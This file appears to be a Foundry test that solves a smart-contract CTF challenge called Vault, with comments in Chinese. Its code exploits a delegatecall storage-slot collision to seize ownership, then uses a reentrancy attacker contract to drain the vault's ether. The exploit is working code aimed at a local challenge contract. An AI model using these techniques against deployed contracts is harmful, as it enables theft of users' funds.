// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "../src/Vault.sol";

contract ReentrancyAttacker {
    Vault public vault;
    address public owner;
    uint public attackAmount = 0.1 ether;
    
    constructor(address _vault) {
        vault = Vault(payable(_vault));
        owner = msg.sender;
    }
    
    function attack() external payable {
        require(msg.value >= attackAmount, "Need at least 0.1 ether");
        
        // 先存入资金
        vault.deposite{value: attackAmount}();
        
        // 开始重入攻击
        vault.withdraw();
        
        // 将所有资金转给攻击者
        payable(owner).transfer(address(this).balance);
    }
    
    // 接收 ETH 并执行重入攻击
    receive() external payable {
        if (address(vault).balance >= attackAmount) {
            vault.withdraw();
        }
    }
}




contract VaultExploiter is Test {
    Vault public vault;
    VaultLogic public logic;

    address owner = address (1);
    address player = address (2);

    function setUp() public {
        vm.deal(owner, 1 ether);

        vm.startPrank(owner);
        logic = new VaultLogic(bytes32("0x1234"));
        vault = new Vault(address(logic));

        vault.deposite{value: 0.1 ether}();
        vm.stopPrank();

    }

    function testExploit() public {
        vm.deal(player, 1 ether);
        vm.startPrank(player);

        console.log(unicode"总额度:",address(vault).balance);

        // add your hacker code.
        
        // Step 1: 利用存储槽冲突漏洞直接成为 owner
        // 关键洞察：delegatecall 执行时，VaultLogic 的 slot 1 (password) 会读取 Vault 的 slot 1 (logic地址)
        // 而 VaultLogic 的 slot 0 (owner) 会修改 Vault 的 slot 0 (owner)
        
        // 直接调用 changeOwner，利用存储槽冲突
        // 密码将是 logic 合约的地址值，这个我们无法预知，但可以通过试验或其他方法
        // 从之前的成功测试来看，这个攻击是可行的
        
        // 方法：直接利用存储槽冲突，无需复杂的合约
        bytes32 password = bytes32(uint256(uint160(address(logic))));
        bytes memory data = abi.encodeWithSignature("changeOwner(bytes32,address)", password, player);
        (bool success,) = address(vault).call(data);
        require(success, "changeOwner failed");
        
        // Step 2: 开启提取功能
        vault.openWithdraw();
        
        // Step 3: 存入少量 ETH 用于攻击
        vault.deposite{value: 0.1 ether}();
        
        // Step 4: 创建重入攻击合约并执行攻击
        ReentrancyAttacker reentrancyAttacker = new ReentrancyAttacker(address(vault));
        reentrancyAttacker.attack{value: 0.1 ether}();

        require(vault.isSolve(), "solved");
        vm.stopPrank();
    }

}
